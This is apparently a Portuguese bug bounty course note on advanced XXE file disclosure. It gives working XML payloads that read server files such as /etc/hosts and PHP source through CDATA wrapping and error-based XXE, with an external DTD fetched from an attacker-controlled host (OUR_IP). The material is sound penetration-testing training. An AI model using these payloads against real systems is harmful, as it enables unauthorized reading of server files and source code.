---
tipo: curso
notion_id: 1c3b843c69aa8141a2e4daa7dc6462a2
fonte_url: https://app.notion.com/p/1c3b843c69aa8141a2e4daa7dc6462a2
titulo_original: Advanced File Disclosure
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Web Attacks
- Web Attacks Notes
tags_originais:
- XML External Entity (XXE) Injection
ultima_edicao_origem: '2025-03-27T17:41:10.473Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Web Attacks/Web Attacks Notes/Advanced File Disclosure 1c3b843c69aa8141a2e4daa7dc6462a2.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: Web Attacks
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Advanced File Disclosure

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Web Attacks|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: XML External Entity (XXE) Injection
Página: 15

### Avançado: Exfiltração com CDATA e XXE Baseado em Erros

Algumas vulnerabilidades XXE podem ser desafiadoras para explorar, especialmente se a aplicação web não exibir diretamente as entradas ou se utilizar formatos de arquivo que não são legíveis através de métodos XXE básicos. Vamos explorar métodos avançados para exfiltrar dados, incluindo o uso de CDATA e a exploração baseada em erros.

### Exfiltração Avançada com CDATA

No caso de dados binários ou formatos que não se ajustam ao XML padrão, podemos usar a tag CDATA. A tag CDATA permite incluir dados brutos que o analisador XML interpreta como texto literal, ignorando a sintaxe XML.

**Passo 1: Definindo Entidades para CDATA**

Vamos definir as entidades necessárias para encapsular o conteúdo do arquivo em uma tag CDATA:

```xml
<!DOCTYPE email [
  <!ENTITY begin "<![CDATA[">
  <!ENTITY file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY end "]]>">
  <!ENTITY joined "&begin;&file;&end;">
]>
```

**Passo 2: Referenciando a Entidade**

Em seguida, precisamos referenciar a entidade `&joined;` na nossa requisição XML para obter o conteúdo do arquivo:

```xml
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA["> <!-- prefixo para a tag CDATA -->
  <!ENTITY % file SYSTEM "file:///var/www/html/submitDetails.php"> <!-- referência ao arquivo externo -->
  <!ENTITY % end "]]>"> <!-- sufixo para a tag CDATA -->
  <!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd"> <!-- referência ao DTD externo -->
  %xxe;
]>
<email>&joined;</email> <!-- referencia a entidade para imprimir o conteúdo do arquivo -->
```

**Passo 3: Servindo o DTD**

Crie e hospede o arquivo `xxe.dtd` contendo a definição das entidades:

```bash
Gabriel D@htb[/htb]$ echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd
Gabriel D@htb[/htb]$ python3 -m http.server 8000
```

Ao enviar essa requisição para a aplicação vulnerável, você deve obter o conteúdo do arquivo `submitDetails.php` diretamente:

![[99 - Anexos/GDS Defence/attachments/5b76f5be-dfca-44a7-aa47-60859b5952ee/Untitled.png]]

Esse método pode ser muito útil para exfiltrar dados quando o formato básico XXE não é suficiente.

### XXE Baseado em Erros

Se a aplicação web não exibir dados XML ou não mostrar erros diretamente, podemos explorar erros internos para exfiltrar dados.

**Passo 1: Causando Erros**

Envie dados XML malformados para tentar induzir erros na aplicação:

![[99 - Anexos/GDS Defence/attachments/9ce067ca-e991-4850-ba79-d5258d3d2965/Untitled.png]]

Isso deve causar um erro, revelando detalhes do servidor, que podemos usar para explorar a vulnerabilidade.

**Passo 2: Criando um DTD para Erros**

Crie um arquivo DTD que combine dados e faça referência a entidades que não existem para causar um erro:

```xml
<!ENTITY % file SYSTEM "file:///etc/hosts">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

**Passo 3: Referenciando o DTD e Entidades**

Hospede o arquivo DTD e faça uma requisição XML que usa este DTD e referencia a entidade de erro:

```xml
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
<email></email>
```

**Passo 4: Exfiltração do Conteúdo**

Se a aplicação mostrar erros, você verá o conteúdo do arquivo `/etc/hosts` no erro:

![[99 - Anexos/GDS Defence/attachments/ca67e8da-e38c-4100-b7b9-63b9e4ce2344/Untitled.png]]

Você pode ajustar o nome do arquivo no DTD para ler outros arquivos, como código-fonte de PHP. Esse método pode ser menos confiável devido a limitações de comprimento e caracteres especiais, mas ainda é útil quando outros métodos falham.

### Resumo

- **CDATA**: Útil para extrair dados brutos, incluindo binários e dados que não se ajustam ao XML padrão.
- **Baseado em Erros**: Explora erros de parsing XML para exfiltrar dados quando a aplicação não exibe diretamente as entradas ou não mostra erros detalhados.

Essas técnicas avançadas ajudam a superar limitações das abordagens básicas e são essenciais para testes de penetração mais profundos e eficazes.
